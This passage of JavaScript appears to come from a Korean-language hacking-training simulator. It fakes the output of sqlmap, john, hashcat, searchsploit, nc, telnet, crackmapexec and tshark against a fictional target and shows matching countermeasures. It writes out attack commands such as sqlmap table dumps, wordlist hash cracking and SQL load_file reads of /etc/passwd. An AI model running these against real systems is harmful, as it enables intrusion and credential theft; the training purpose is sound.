        out(banner + sqlmapPwBlock(accts, M.targetIP || 'ubuntu-arena') + `\n\n[*] DB 계정 비밀번호가 시스템 계정에 재사용됐어요 → ${M.sshUser} / ${secret} 로 SSH 접속하세요.` + edu(`\n\n💡 sqlmap --passwords 는 DB 서버 계정(mysql.user) 해시를 통째로 덤프하고 사전 공격으로 자동 크랙해요.\n   편하지만 수백~수천 요청 + 사전 대입이라 가장 시끄러워요 — WAF/IDS·추적도에 바로 걸립니다.\n   대책: 강한 해시(bcrypt/argon2)·DB 계정 최소 권한·비번 재사용 금지·속도 제한.`), 'g');
        M.blindSqliStage = 4; if (M.blindExtract) { M.blindExtract.done = true; M.blindExtract.full = secret; }
        if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      }
      else if (arg.includes('--dump') || arg.includes('-T') || arg.includes('-D')) {
        out(banner + `\n[INFO] testing connection to the target URL\n[INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'\n[INFO] parameter 'id' is 'AND boolean-based blind' injectable\n[INFO] testing 'MySQL >= 5.0.12 time-based blind'\n[INFO] parameter 'id' is 'MySQL time-based blind' injectable\n[INFO] retrieved: ${secret}\nDatabase: ${bsd.dbName}\nTable: ${bsd.table}\n[${bsd.users.length} entries]\n${'─'.repeat(60)}\n| ${bsd.cols.map(c2 => c2.padEnd(12)).join(' | ')} |\n${'─'.repeat(60)}\n${bsd.users.map(u => '| ' + bsd.cols.map(c2 => String(u[c2]).padEnd(12)).join(' | ') + ' |').join('\n')}\n${'─'.repeat(60)}\n[*] 자동 추출 완료 — ${M.sshUser} / ${secret}` + edu(`\n\n💡 sqlmap은 수백 건의 참/거짓·시간지연 요청을 자동으로 보내\n   한 글자씩(Blind) 추출해 줍니다. 빠르지만 요청량이 많아 탐지(추적도)에 취약해요.\n   수동 Blind 추출이 더 조용합니다. 대책: Prepared Statement, WAF, 속도 제한.`), 'g');
        M.blindSqliStage = 4; if (M.blindExtract) { M.blindExtract.done = true; M.blindExtract.full = secret; }
        if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      } else {
        out(banner + `\n[INFO] testing connection to the target URL\n[INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable\n[INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'\n[INFO] parameter 'id' appears to be 'AND boolean-based blind' injectable\n[INFO] the back-end DBMS is MySQL\nback-end DBMS: MySQL >= 5.0.12\n\n[*] 다음: sqlmap -u "${t}" --dump -T users  (users 테이블 자동 추출)`, 'g');
        M.blindSqliStage = Math.max(M.blindSqliStage, 2);
      }
    }
    else if (M.attackPath === 'sqli_union' && M.sqliData && (t.includes('/search') || t.includes('q='))) {
      const sd = M.sqliData;
      if (arg.includes('--passwords')) {
        const secret = ((sd.users.find(u => u.username === M.sshUser) || {}).password) || M.sshPw;
        const accts = sqlmapDbAccounts((M.def && M.def.seed) || sd.dbName);
        bumpNoise(8); // 사전 대입(dictionary)은 sqlmap 중 가장 시끄럽다
        out(banner + sqlmapPwBlock(accts, M.targetIP || 'ubuntu-arena') + `\n\n[*] DB 계정 비밀번호가 시스템 계정에 재사용됐어요 → ${M.sshUser} / ${secret} 로 SSH 접속하세요.` + edu(`\n\n💡 sqlmap --passwords 는 DB 서버 계정(mysql.user) 해시를 통째로 덤프하고 사전 공격으로 자동 크랙해요.\n   편하지만 수백~수천 요청 + 사전 대입이라 가장 시끄러워요 — WAF/IDS·추적도에 바로 걸립니다.\n   대책: 강한 해시(bcrypt/argon2)·DB 계정 최소 권한·비번 재사용 금지·속도 제한.`), 'g');
        M.sqliDone = true; if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      }
      else if (arg.includes('--dump') || arg.includes('-D')) {
        out(banner + `\n[INFO] fetching columns for table '${sd.table}' in database '${sd.dbName}'\n[INFO] fetching entries for table '${sd.table}' in database '${sd.dbName}'\nDatabase: ${sd.dbName}\nTable: ${sd.table}\n[${sd.cols.length} columns]\n${'─'.repeat(60)}\n| ${sd.cols.map(c2 => c2.padEnd(12)).join(' | ')} |\n${'─'.repeat(60)}\n${sd.users.map(u => '| ' + sd.cols.map(c2 => String(u[c2]).padEnd(12)).join(' | ') + ' |').join('\n')}\n${'─'.repeat(60)}` + edu(`\n\n💡 UNION SQL Injection + sqlmap:\n   sqlmap은 UNION SELECT의 컬럼 수를 자동으로 맞추고,\n   information_schema에서 테이블·컬럼 구조를 파악한 뒤 데이터를 추출해요.\n   대책: Prepared Statement, ORM, WAF, DB 계정 최소 권한.`), 'g');
        M.sqliDone = true;
        if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      } else if (arg.includes('--tables') || arg.includes('-T')) {
        out(banner + `\n[INFO] testing connection to the target URL\n[INFO] the back-end DBMS is MySQL\nback-end DBMS: MySQL >= 5.0\n[INFO] fetching tables for database: '${sd.dbName}'\nDatabase: ${sd.dbName}\n[3 tables]\n+──────────────+\n| ${sd.table.padEnd(12)} |\n| sessions     |\n| config       |\n+──────────────+\n\n[*] 다음: sqlmap -u "${t}" -D ${sd.dbName} -T ${sd.table} --dump`, 'g');
        M.sqlmapStage = 2;
      } else {
        out(banner + `\n[INFO] testing connection to the target URL\n[INFO] testing 'AND boolean-based blind'\n[INFO] testing 'UNION query'\n[INFO] target URL appears to be UNION injectable with 4 columns\n[INFO] the back-end DBMS is MySQL\nback-end DBMS: MySQL >= 5.0\n\navailable databases [2]:\n[*] ${sd.dbName}\n[*] information_schema\n\n[*] 다음: sqlmap -u "${t}" -D ${sd.dbName} --tables`, 'g');
        M.sqlmapStage = 1;
      }
    } else {
      out(banner + `\n[INFO] testing connection to the target URL\n[WARNING] ${t} does not seem to be injectable\n[INFO] 이 URL에서는 SQL injection 취약점이 발견되지 않았습니다.\n[*] 다른 접근 경로(nikto, gobuster)를 시도해 보세요.`, 'w');
    }
  }
  // ── 비밀번호 크래킹 도구 ──
  else if (c === 'john') {
    const f = arg.replace(/--wordlist=\S+\s*/, '').replace(/--format=\S+\s*/, '').trim();
    if (!f) return out('john: 사용법 — john --wordlist=/usr/share/wordlists/rockyou.txt <해시파일>', 'e');
    if (M.dbPentest && M.dbHashesDumped) {
      const DB = M.dbPentest, pivot = DB.mode === 'pivot';
      out(`Using default input encoding: UTF-8\nLoaded ${DB.userHashes.length} password hashes (mysql-sha1)\nPress 'q' or Ctrl-C to abort\n${DB.crackPw.padEnd(16)}(${DB.crackUser})\n1g 0:00:04 DONE (${new Date().toTimeString().slice(0,8)})\nSession completed` +
        (pivot
          ? edu('\n\n💡 DB 계정 ' + DB.crackUser + ' 의 비밀번호가 크랙됐어요.\n   이 비밀번호가 OS 계정에도 재사용되는지 확인하세요 — ssh ' + DB.crackUser + '@ubuntu-arena 로 접속해 보세요.\n   (SELECT load_file("/etc/passwd"); 로 계정 존재도 확인할 수 있어요.)\n   대책: DB·OS 비밀번호 분리, 강한 비밀번호·계정 잠금.')
          : edu('\n\n💡 덤프한 DB 해시 중 약한 것(' + DB.crackUser + ')이 크랙됐어요.\n   이제 과도한 FILE 권한을 확인해 서버 파일을 읽어 보세요:\n   SHOW VARIABLES LIKE "secure_file_priv"; → SELECT load_file("/etc/passwd");\n   대책: 강한 비밀번호·해시 솔트, 계정 잠금, 최소 권한.')), 'g');
      if (pivot) { M.dbCredFound = true; redGoal(1); } else redGoal(3);
      return;
    }
    if (M.hashFile && f === M.hashFile) {
      out(`Using default input encoding: UTF-8\nLoaded 1 password hash (sha512crypt [SHA-512 128/128 SSE2])\nPress 'q' or Ctrl-C to abort\n${M.sshPw}         (${M.sshUser})\n1g 0:00:03 DONE (${new Date().toTimeString().slice(0,8)})\nSession completed`, 'g');
      if (!M.enumDone) { M.enumDone = true; redGoal(1); }
    } else out(`Using default input encoding: UTF-8\nNo password hashes loaded (파일을 찾을 수 없습니다: ${f})\n\n해시 파일을 먼저 확보하세요. 웹에서 노출된 shadow 파일이나 데이터베이스 덤프를 찾아보세요.`, 'w');
  }
  else if (c === 'hashcat') {
    const mm = arg.match(/-m\s*(\d+)/), f = arg.replace(/-m\s*\d+\s*/, '').replace(/-a\s*\d+\s*/, '').replace(/\S+\.txt\s*/, '').trim();
    if (!arg.includes('-m')) return out('hashcat: 사용법 — hashcat -m 1800 -a 0 <해시파일> <wordlist>', 'e');
    if (M.hashFile && arg.includes(M.hashFile)) {
      out(`hashcat (v6.2.6) starting\nApplicable optimizers: Zero-Byte, Single-Hash, Single-Salt\n\n${M.crackedHash}:${M.sshPw}\n\nSession..........: hashcat\nStatus...........: Cracked\nHash.Mode........: 1800 (sha512crypt)\nTime.Started.....: ${new Date().toTimeString().slice(0,8)}\nSpeed.#1.........: 1234 H/s`, 'g');
      if (!M.enumDone) { M.enumDone = true; redGoal(1); }
    } else out(`hashcat: 해시 파일을 찾을 수 없습니다. 먼저 해시를 확보하세요.`, 'w');
  }
  else if (c === 'searchsploit') {
    const q = arg.trim();
    if (!q) return out('searchsploit: 사용법 — searchsploit <키워드> (예: searchsploit apache 2.4)', 'e');
    const lq = q.toLowerCase();
    let results = '----------------------------------------------- ---------------------------------\n Exploit Title                                  |  Path\n----------------------------------------------- ---------------------------------\n';
    if (lq.includes('apache')) results += ' Apache 2.4.49 - Path Traversal (CVE-2021-41773)| exploits/linux/remote/50383.sh\n Apache 2.4.50 - RCE (CVE-2021-42013)           | exploits/linux/remote/50406.sh\n';
    else if (lq.includes('ssh') || lq.includes('openssh')) results += ' OpenSSH 7.2p2 - Username Enumeration           | exploits/linux/remote/40136.py\n OpenSSH < 7.7 - User Enumeration (CVE-2018-15473)| exploits/linux/remote/45233.py\n';
    else if (lq.includes('php')) results += ' PHP 8.1.0-dev - Backdoor RCE                   | exploits/php/webapps/49933.py\n PHP < 5.6.12 - CGI Argument Injection           | exploits/multiple/remote/18836.py\n';
    else if (lq.includes('dirty') || lq.includes('0847') || lq.includes('dirtypipe')) results += ' Linux Kernel 5.8+ - DirtyPipe LPE (CVE-2022-0847)| exploits/linux/local/50808.c\n Linux Kernel 5.8+ - DirtyPipe /etc/passwd Overwrite| exploits/linux/local/50808-2.c\n';
    else if (lq.includes('kernel') || lq.includes('5.8') || lq.includes('5.15') || lq.includes('privilege')) results += ' Linux Kernel 5.8+ - DirtyPipe (CVE-2022-0847)  | exploits/linux/local/50808.c\n Linux Kernel < 5.11 - Netfilter LPE             | exploits/linux/local/50135.c\n Linux Kernel 5.x - OverlayFS LPE (CVE-2021-3493)| exploits/linux/local/49688.c\n';
    else if (lq.includes('vsftpd')) results += ' vsftpd 2.3.4 - Backdoor Command Execution       | exploits/unix/remote/17491.rb\n vsftpd 3.0.3 - Remote Denial of Service         | exploits/linux/dos/49719.py\n';
    else if (lq.includes('samba') || lq.includes('smb')) results += ' Samba 3.5.0-4.4.14 - is_known_pipename() RCE   | exploits/linux/remote/42084.rb\n Samba < 4.7.12 - Heap Memory Info Leak           | exploits/linux/remote/48006.py\n';
    else results += ' (검색 결과 없음 — 다른 키워드를 시도해 보세요)\n';
    results += '----------------------------------------------- ---------------------------------';
    out(results, results.includes('검색 결과 없음') ? 'w' : 'g');
  }
  // ── 접속/전송 도구 ──
  else if (c === 'wget') {
    const url = arg.replace(/-O\s+\S+\s*/, '').replace(/-q\s*/, '').trim();
    if (!url) return out('wget: 사용법 — wget <url>', 'e');
    const page = M.targetWeb[url] || M.targetWeb[url.replace(/\/$/, '')] || M.targetWeb[url + '/'];
    if (!page) { out(`wget: unable to resolve host address '${url}' — 404`, 'e'); return; }
    out(`--${new Date().toTimeString().slice(0,8)}--  ${url}\n접속 ${M.targetIP}:80... 접속됨.\nHTTP 요청 보냄, 응답 대기 중... 200 OK\n길이: ${page.body.length} [text/html]\n저장: 'index.html'\n\nindex.html          100%[==================>]  ${page.body.length}  --.-KB/s    0.0s 소요\n\n'index.html' 저장 완료`, 'g');
    if (page.reveals && !M.enumDone) { M.enumDone = true; redGoal(1); }
  }
  else if (c === 'ftp') {
    const t = arg.trim();
    if (!t) return out('ftp: 사용법 — ftp <대상>', 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`ftp: connect: ${t} — Name or service not known`, 'e');
    const hasFTP = M.targetPorts.some(p => p.port === 21);
    if (!hasFTP) { out(`ftp: connect: ${t} — Connection refused (21/tcp 닫힘).\nnmap으로 열린 포트를 확인하세요.`, 'e'); return; }
    out(`Connected to ${t}.\n220 (vsFTPd 3.0.5)`, 'g');
    askPw(`Name (${t}:kali): `, uname => {
      if (!uname) uname = 'kali';
      out(`331 Please specify the password.`);
      askPw('Password: ', pw => {
        if (uname === M.sshUser && pw === M.sshPw) {
          out(`230 Login successful.\nRemote system type is UNIX.\nUsing binary mode to transfer files.` + edu('\n\n💡 FTP 로그인 성공! 이제 put <파일> 으로 파일을 업로드하세요.\n   quit 으로 FTP를 종료합니다.'), 'g');
          M.ftpMode = true; M.ftpCwd = '/home/' + uname; setPrompt();
        } else {
          out('530 Login incorrect.\nLogin failed.', 'e');
          noise(3);
        }
      });
    });
  }
  else if (c === 'mongo' || c === 'mongosh') {
    const hm = arg.match(/--host\s+(\S+)/);
    const t = hm ? hm[1] : arg.replace(/--\S+/g, '').trim();
    if (!t) return out(`${c}: 사용법 — ${c} --host <대상>`, 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`${c}: connect failed: ${t} — host not found`, 'e');
    const hasMongo = M.targetPorts.some(p => p.port === 27017 && p.state === 'open');
    if (!hasMongo) { out(`${c}: connect failed: ${t}:27017 — Connection refused\nnmap으로 열린 포트를 확인하세요.`, 'e'); return; }
    if (M.nosqlData) {
      out(`MongoDB shell version v5.0.21\nconnecting to: mongodb://${t}:27017\nImplicit session: session { "id" : UUID("a1b2c3d4-e5f6-7890-abcd-ef1234567890") }\nMongoDB server version: 5.0.21\n\n> ` + edu('\n\n💡 MongoDB에 인증 없이 접속됐어요! (NoAuth)\n   show dbs → 데이터베이스 목록 확인\n   use <db> → 데이터베이스 선택\n   show collections → 컬렉션 목록\n   db.users.find() → 사용자 데이터 조회'), 'g');
      M.mongoMode = true; setPrompt();
    } else {
      out(`${c}: connect failed: authentication required\n이 서버의 MongoDB는 인증이 활성화되어 있습니다.`, 'w');
    }
  }
  else if (c === 'nc' || c === 'netcat' || c === 'ncat') {
    const pm = arg.match(/-p\s+(\d+)/);
    const t = arg.replace(/-[vzn]+\s*/g, '').replace(/-p\s+\d+\s*/g, '').trim(), parts = t.split(/\s+/), host = parts[0], port = parts[1] || (pm && pm[1]);
    if (!host || !port) return out('nc: 사용법 — nc <대상> <포트> 또는 nc -zv <대상> <포트>', 'e');
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`nc: connect to ${host}: No route to host`, 'e');
    const pp = parseInt(port), isOpen = M.targetPorts.some(p => p.port === pp && p.state === 'open');
    if (isOpen) {
      if (pp === 25) {
        out(`Connection to ${host} ${port} port [tcp/smtp] succeeded!\n220 ubuntu-arena ESMTP Postfix (Ubuntu)` + edu('\n\n💡 SMTP(25/tcp)에 접속했어요!\n   VRFY <사용자> → 사용자 존재 여부 확인\n   QUIT → 종료'), 'g');
        M.smtpMode = true; setPrompt(); return;
      }
      let b = `Connection to ${host} ${port} port [tcp/*] succeeded!`; if (pp === 22) b += '\nSSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6'; else if (pp === 21) b += '\n220 (vsFTPd 3.0.5)'; else if (pp === 80) b += '\nHTTP/1.1 200 OK'; out(b, 'g');
    } else out(`nc: connect to ${host} port ${port} (tcp) failed: Connection refused`, 'e');
  }
  else if (c === 'smbclient') {
    const t = arg.replace(/-L\s*/, '').replace(/-N\s*/, '').trim();
    if (!t) return out('smbclient: 사용법 — smbclient -L <대상> -N', 'e');
    const hasSMB = M.targetPorts.some(p => p.port === 445 || p.port === 139);
    if (hasSMB) out(`\tSharename       Type      Comment\n\t---------       ----      -------\n\tIPC$            IPC       IPC Service (ubuntu-arena)\n\tprint$          Disk      Printer Drivers\nSMB1 disabled -- no workgroup available`, 'g');
    else out(`smbclient: ${t} — SMB 서비스를 찾을 수 없습니다 (445/139 닫힘).`, 'w');
  }
  // ── 원격 접속 (레거시) ──
  else if (c === 'rsh') {
    const parts = arg.split(/\s+/), host = parts[0], rcmd = parts.slice(1).join(' ');
    if (!host) return out('rsh: 사용법 — rsh <대상> <명령> (예: rsh ubuntu-arena id)', 'e');
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`rsh: ${host}: No route to host`, 'e');
    out(`rsh: connect to ${host} (514/tcp): Connection refused` + edu('\n\n💡 rsh(Remote Shell)는 1980년대 유닉스 원격 명령 프로토콜이에요.\n   인증·암호화 없이 명령을 실행할 수 있어, 오늘날엔 SSH로 대체되었지만\n   레거시 시스템에 남아있으면 무인증 원격 실행의 심각한 취약점이 됩니다.\n   .rhosts 파일에 + +가 있으면 모든 호스트에서 접속 허용!'), 'w');
  }
  else if (c === 'rlogin') {
    const lm = arg.match(/-l\s+(\S+)/), host = arg.replace(/-l\s+\S+\s*/, '').trim();
    if (!host) return out('rlogin: 사용법 — rlogin -l <사용자> <대상>', 'e');
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`rlogin: ${host}: No route to host`, 'e');
    const user = lm ? lm[1] : 'kali';
    out(`Trying ${M.targetIP}...\nrlogin: connect to ${host} (513/tcp): Connection refused` + edu('\n\n💡 rlogin(Remote Login)은 rsh 계열 원격 접속 프로토콜이에요.\n   .rhosts 파일로 신뢰 호스트를 설정하면 비밀번호 없이 로그인 가능하여\n   IP 스푸핑 공격에 취약합니다. 현재는 SSH가 완전히 대체합니다.'), 'w');
  }
  else if (c === 'rexec') {
    const parts = arg.split(/\s+/), host = parts[0], rcmd = parts.slice(1).join(' ');
    if (!host) return out('rexec: 사용법 — rexec <대상> <명령> (예: rexec ubuntu-arena id)', 'e');
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`rexec: ${host}: No route to host`, 'e');
    out(`rexec: connect to ${host} (512/tcp): Connection refused` + edu('\n\n💡 rexec(Remote Execution)는 512/tcp를 사용하는 원격 명령 프로토콜이에요.\n   rsh와 달리 사용자명+비밀번호 인증이 필요하지만, 자격증명이 평문으로\n   전송되어 네트워크 스니핑에 취약합니다.\n   tcpdump 한 줄이면 계정 정보가 그대로 노출돼요.\n   대책: inetd/xinetd에서 비활성화, SSH로 완전 대체.'), 'w');
  }
  else if (c === 'rshx') {
    const t = arg.trim() || 'ubuntu-arena';
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`rshx: ${t}: No route to host`, 'e');
    const ports = [[512, 'rexec'], [513, 'rlogin'], [514, 'rsh']];
    const lines = ports.map(([p, s]) => `  ${p}/tcp (${s.padEnd(6)}) — ${M.targetPorts.some(pp => pp.port === p) ? 'open ⚠' : 'closed'}`).join('\n');
    out(`[*] rshx v1.2 — r-services trust exploitation scanner\n[*] Target: ${t} (${M.targetIP})\n\n[*] Service Scan:\n${lines}\n\n[*] Trust Relationship Check:\n  /etc/hosts.equiv   — ${ports.some(([p]) => M.targetPorts.some(pp => pp.port === p)) ? 'checking...' : 'N/A (all ports closed)'}\n  ~/.rhosts           — ${ports.some(([p]) => M.targetPorts.some(pp => pp.port === p)) ? 'checking...' : 'N/A (all ports closed)'}\n\n[-] r-services 모두 비활성화 상태` + edu(`\n\n💡 rshx는 r-services(rsh/rlogin/rexec)의 신뢰 관계를 일괄 탐색하는 도구예요.\n   .rhosts에 '+ +'가 있으면 → 모든 호스트에서 무인증 원격 실행 허용\n   hosts.equiv에 '+'가 있으면 → 같은 사용자명의 모든 외부 접속 허용\n   이런 레거시 신뢰 모델은 ARP 스푸핑이나 DNS 위조로 쉽게 우회됩니다.\n   대책: r-service 완전 제거, .rhosts·hosts.equiv 파일 삭제, SSH 키 인증 전환.`), 'w');
  }
  else if (c === 'telnet') {
    const parts = arg.split(/\s+/), host = parts[0], port = parseInt(parts[1] || '23');
    if (!host) return out('telnet: 사용법 — telnet <대상> [포트]', 'e');
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`telnet: ${host}: Name or service not known`, 'e');
    const isOpen = M.targetPorts.some(p => p.port === port && p.state === 'open');
    if (!isOpen) { out(`Trying ${M.targetIP}...\ntelnet: Unable to connect to remote host: Connection refused (${port}/tcp)` + edu('\n\n💡 Telnet은 최초의 원격 접속 프로토콜(1969)이에요.\n   모든 통신이 평문 전송 → SSH(1995)가 완전 대체.\n   배너 그래빙 용도로 다른 포트 연결도 가능합니다.'), 'w'); return; }
    if (port === 25) {
      out(`Trying ${M.targetIP}...\nConnected to ${host}.\nEscape character is '^]'.\n220 ubuntu-arena ESMTP Postfix (Ubuntu)` + edu('\n\n💡 SMTP(25/tcp)에 접속했어요!\n   HELO <도메인> → 인사\n   VRFY <사용자> → 사용자 존재 여부 확인 (사용자 열거!)\n   QUIT → 종료'), 'g');
      M.smtpMode = true; setPrompt(); return;
    }
    const rh = M.rabbitHoles && M.rabbitHoles.find(r => r.port === port);
    const banner = rh ? (rh.trap === 'proxy-auth' ? 'HTTP/1.1 407 Proxy Authentication Required\nProxy-Authenticate: Basic realm="Squid proxy-caching web server"\n\n(프록시 인증 필요 — 유효한 자격증명 없이는 진행 불가)'
      : rh.trap === 'self-signed' ? 'HTTP/1.1 200 OK\nContent-Type: text/html\n\n<html><body><h1>Certificate Error</h1><p>self-signed certificate — 브라우저가 차단합니다</p></body></html>'
      : rh.trap === 'fake-panel' ? '220 Zeus Admin Panel v3.0\nLogin: admin\nPassword: ****\nAccess Denied. (허니팟 — 실제 서비스 아님)'
      : '') : port === 22 ? 'SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6' : port === 80 ? 'HTTP/1.1 400 Bad Request' : port === 21 ? '220 ProFTPD Server' : '';
    out(`Trying ${M.targetIP}...\nConnected to ${host}. Escape character is '^]'.\n${banner}` + (rh ? edu('\n\n💡 이 포트는 디코이(미끼) 서비스입니다!\n   실제 공격에서도 허니팟이나 미끼 서비스가 있어요.\n   시간을 낭비하지 말고 nmap 결과에서 핵심 서비스를 집중 공략하세요.') : '') + edu('\n\n💡 Telnet(23/tcp)은 1969년 개발된 최초의 원격 접속 프로토콜이에요.\n   모든 통신(비밀번호 포함)이 평문으로 전송되어,\n   같은 네트워크의 tcpdump로 계정이 그대로 노출됩니다.\n   배너 그래빙: telnet <호스트> <포트>로 서비스 버전 확인 가능.'), 'g');
  }
  else if (c === 'crackmapexec' || c === 'cme') {
    const proto = rest[0] || '', t = rest[1] || '';
    if (!proto || !t) return out('crackmapexec: 사용법 — crackmapexec <프로토콜> <대상>\n  예: crackmapexec smb ubuntu-arena\n      cme ssh ubuntu-arena -u user -p pass', 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`crackmapexec: ${t}: Connection failed`, 'e');
    if (proto === 'smb') {
      const ok = M.targetPorts.some(p => p.port === 445 || p.port === 139);
      if (ok) out(`SMB   ${M.targetIP}  445  UBUNTU-ARENA  [*] Linux (name:UBUNTU-ARENA) (signing:False) (SMBv1:True)\nSMB   ${M.targetIP}  445  UBUNTU-ARENA  [-] \\\\:  STATUS_ACCESS_DENIED` + edu('\n\n💡 CrackMapExec(CME)는 AD·SMB 환경의 횡이동 자동화 도구예요.\n   • Pass-the-Hash: NTLM 해시만으로 인증\n   • smbexec/wmiexec으로 원격 코드 실행\n   • 비밀번호 스프레이: 여러 계정에 같은 비번 시도\n   대책: SMB 서명 강제, LAPS, 횡이동 모니터링.'), 'g');
      else out(`SMB   ${M.targetIP}  [*] 연결 실패 — SMB(445/139) 닫힘.` + edu('\n\n💡 crackmapexec smb는 445/139 포트가 열려 있어야 합니다.'), 'w');
    } else if (proto === 'ssh') {
      const ok = M.targetPorts.some(p => p.port === 22), um = arg.match(/-u\s+(\S+)/), pm = arg.match(/-p\s+(\S+)/);
      if (ok) out(`SSH   ${M.targetIP}  22  UBUNTU-ARENA  [*] SSH-2.0-OpenSSH_8.9p1\n${um && pm ? `SSH   ${M.targetIP}  22  UBUNTU-ARENA  [-] ${um[1]}:${pm[1]} Authentication failed.` : `SSH   ${M.targetIP}  22  UBUNTU-ARENA  [*] -u <사용자> -p <비밀번호> 필요`}` + edu('\n\n💡 cme ssh는 SSH 비밀번호 스프레이에 사용돼요.\n   hydra보다 느리지만 여러 프로토콜을 하나의 도구로 커버합니다.'), 'g');
      else out(`SSH   ${M.targetIP}  [*] 연결 실패 — SSH(22) 닫힘.`, 'w');
    } else out(`crackmapexec: 지원 프로토콜 — smb, ssh\n  예: cme smb ${M.targetIP}`, 'e');
  }
  else if (c === 'msfconsole') {
    out(`       =[ metasploit v6.3.44-dev                          ]\n+ -- --=[ 2367 exploits - 1232 auxiliary - 420 post       ]\n+ -- --=[ 1388 payloads - 46 encoders - 11 nops          ]\n+ -- --=[ 9 evasion                                      ]\n\nMetasploit tip: Search can apply complex filters — \`help search\`\n\nmsf6 > ⚠ 훈련 터미널에서는 대화형 콘솔을 지원하지 않습니다.\n개별 도구를 직접 실행하세요:\n  nmap ubuntu-arena            — 포트 스캔\n  searchsploit <키워드>         — 취약점 검색\n  hydra -l user -P list ssh:// — 비밀번호 공격\n  nc -zv host port             — 배너 그래빙\n  snmp-check -c public host    — SNMP 열거`, 'w');
  }
  else if (c === 'tcpdump') {
    const im = arg.match(/-i\s+(\S+)/), iface = im ? im[1] : 'eth0';
    const ts = new Date().toTimeString().slice(0, 8);
    const sp = 50000 + Math.floor(Math.random() * 15000);
    addSharkPacket('TCP', '10.66.0.9', M.targetIP, `${sp} → 22 [SYN]`);
    addSharkPacket('TCP', M.targetIP, '10.66.0.9', `22 → ${sp} [SYN, ACK]`);
    addSharkPacket('ARP', '10.66.0.1', M.targetIP, `Who has ${M.targetIP}?`);
    addSharkPacket('ARP', M.targetIP, '10.66.0.1', `${M.targetIP} is-at 02:42:0a:42:01:64`);
    out(`tcpdump: listening on ${iface}, link-type EN10MB (Ethernet), snapshot length 262144 bytes\n${ts}.123456 IP 10.66.0.9.${sp} > ${M.targetIP}.22: Flags [S], seq 0, win 64240, length 0\n${ts}.123789 IP ${M.targetIP}.22 > 10.66.0.9.${sp}: Flags [S.], seq 0, ack 1, win 65160, length 0\n${ts}.124012 ARP, Request who-has ${M.targetIP} tell 10.66.0.1, length 28\n${ts}.124234 ARP, Reply ${M.targetIP} is-at 02:42:0a:42:01:64, length 28\n4 packets captured  |  0 dropped by kernel` + edu('\n\n💡 tcpdump는 수동 정찰(Passive Recon)의 대표 도구예요.\n   🔇 패킷을 수신만 하므로 IDS에 탐지되지 않아요!\n   🗡️ 공격: 평문 프로토콜(telnet·rsh·ftp) 스니핑 → 비밀번호 노출\n   🛡️ 방어: 의심 트래픽 캡처 → 포렌식 분석\n   -w dump.pcap 으로 저장하면 Wireshark에서 상세 분석 가능합니다.'), 'g');
  }
  else if (c === 'tshark') {
    const im = arg.match(/-i\s+(\S+)/), iface = im ? im[1] : 'eth0';
    const rm = arg.match(/-r\s+(\S+)/), pcapFile = rm ? rm[1] : null;
    const ym = arg.match(/-Y\s+["']?([^"']+)["']?/), filter = ym ? ym[1].trim() : null;
    const ts = new Date().toTimeString().slice(0, 8);
    const sp = 50000 + Math.floor(Math.random() * 15000);
    if (pcapFile) {
      if (pcapFile === 'capture.pcap' || pcapFile === '/tmp/capture.pcap') {
        if (filter && filter.includes('http.cookie')) {
          addSharkPacket('HTTP', '10.66.50.2', M.targetIP, 'POST /login  Cookie: session=abc123; role=user');
          addSharkPacket('HTTP', M.targetIP, '10.66.50.2', '200 OK  Set-Cookie: session=abc123; role=user; HttpOnly=false');
          out(`tshark: reading from '${pcapFile}'...\n\n  1 ${ts}.100  10.66.50.2 → ${M.targetIP}  HTTP  POST /login\n    Cookie: session=abc123; role=user\n\n  2 ${ts}.200  ${M.targetIP} → 10.66.50.2  HTTP  200 OK\n    Set-Cookie: session=abc123; role=user; HttpOnly=false\n\n2 packets (1 displayed)` + edu('\n\n💡 tshark -Y "http.cookie" 필터로 쿠키가 포함된 패킷만 추출했어요.\n   HttpOnly=false → JavaScript에서 쿠키 접근 가능 (XSS 위험)\n   role=user → 쿠키에 역할 정보가 평문으로 저장됨 (변조 가능)\n   🛡️ 방어: HttpOnly+Secure 플래그, 역할은 서버 측 세션 저장'), 'g');
        } else if (filter && (filter.includes('ftp') || filter.includes('tcp.port == 21'))) {
          addSharkPacket('FTP', '10.66.50.2', M.targetIP, `USER ${M.sshUser}`);
          addSharkPacket('FTP', M.targetIP, '10.66.50.2', '331 Password required');
          addSharkPacket('FTP', '10.66.50.2', M.targetIP, `PASS ${M.sshPw}`);
          addSharkPacket('FTP', M.targetIP, '10.66.50.2', '230 Login successful');
          out(`tshark: reading from '${pcapFile}'...\n\n  1 ${ts}.100  10.66.50.2 → ${M.targetIP}  FTP  Request: USER ${M.sshUser}\n  2 ${ts}.150  ${M.targetIP} → 10.66.50.2  FTP  Response: 331 Password required\n  3 ${ts}.200  10.66.50.2 → ${M.targetIP}  FTP  Request: PASS ${M.sshPw}\n  4 ${ts}.250  ${M.targetIP} → 10.66.50.2  FTP  Response: 230 Login successful\n\n4 packets` + edu('\n\n💡 FTP는 평문 프로토콜이라 사용자명과 비밀번호가 그대로 노출돼요!\n   🛡️ 방어: SFTP(SSH FTP) 또는 FTPS(FTP over TLS)로 전환하세요.'), 'g');
        } else {
          addSharkPacket('HTTP', '10.66.50.2', M.targetIP, `POST /login  user=${M.sshUser}&password=****`);
          addSharkPacket('HTTP', M.targetIP, '10.66.50.2', '200 OK  Set-Cookie: session=abc123');
          addSharkPacket('TCP', '10.66.50.2', M.targetIP, 'SYN [22/ssh]');
          addSharkPacket('ARP', '10.66.0.1', M.targetIP, `Who has ${M.targetIP}?`);
